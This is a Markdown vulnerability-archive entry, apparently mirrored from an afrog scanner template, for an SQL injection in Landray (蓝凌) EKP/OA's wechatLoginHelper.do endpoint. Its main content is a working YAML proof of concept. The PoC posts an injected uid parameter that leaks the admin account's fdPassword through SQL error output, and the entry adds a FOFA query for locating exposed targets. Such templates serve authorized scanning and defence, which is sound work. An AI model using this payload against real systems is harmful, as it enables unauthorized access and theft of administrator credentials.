---
title: 'landray-wechat-loginhelper-sqli: 蓝凌OA wechatLoginHelper存在SQL注入'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-wechat-loginhelper-sqli.yaml
biupoc_url: https://poc.biu.life/ti/P_BauHaGznohb84pSSGS2Op6QjmgfFI-2l9sBtBYHhb96JO0r4AcvYOqfBN5hyQl_F6G-A6wHWzLTc-67zgSDltTd5jk7Xz_BRtqU3rZ9u6ScX8N4Lb3nNGC9w
references:
- https://github.com/Sec-Fork/POC-eeee/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8COA-WechatLoginHelper.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36334672/article/details/136449649
- https://cn-sec.com/archives/2534179.html
- https://cn-sec.com/archives/2532828.html
- https://cn-sec.com/archives/2535378.html
- https://get-shell.com/1202.html
- https://blog.csdn.net/user_hs/article/details/144820856
---

# landray-wechat-loginhelper-sqli: 蓝凌OA wechatLoginHelper存在SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P_BauHaGznohb84pSSGS2Op6QjmgfFI-2l9sBtBYHhb96JO0r4AcvYOqfBN5hyQl_F6G-A6wHWzLTc-67zgSDltTd5jk7Xz_BRtqU3rZ9u6ScX8N4Lb3nNGC9w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Landray-OA系统"

## PoC

```yaml
id: landray-wechat-loginhelper-sqli

info:
  name: 蓝凌OA wechatLoginHelper存在SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: app="Landray-OA系统"
  reference:
    - https://mp.weixin.qq.com/s/vwJjmb_Im6Z7-2EVSfY5-g
  tags: landray,sqli
  created: 2024/02/29

set:
  randstr: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /third/wechat/wechatLoginHelper.do
      body: method=edit&uid=1'and+(SELECT+fdPassword%2B'----{{randstr}}'+FROM+com.landray.kmss.sys.organization.model.SysOrgPerson+where+fdLoginName='admin')=1+and+'1'='1
    expression: response.status == 200 && response.body.bcontains(b'java.sql.SQLException') && response.body.bcontains(bytes(randstr))
expression: r0()
```

独立文件：[`pocs/2025/2025_landray-wechat-loginhelper-sqli-蓝凌oa-wechatloginhelper存在sql注入.yaml`](../../pocs/2025/2025_landray-wechat-loginhelper-sqli-蓝凌oa-wechatloginhelper存在sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-wechat-loginhelper-sqli.yaml
- https://github.com/Sec-Fork/POC-eeee/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8COA-WechatLoginHelper.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36334672/article/details/136449649
- https://cn-sec.com/archives/2534179.html
- https://cn-sec.com/archives/2532828.html
- https://cn-sec.com/archives/2535378.html
- https://get-shell.com/1202.html
- https://blog.csdn.net/user_hs/article/details/144820856
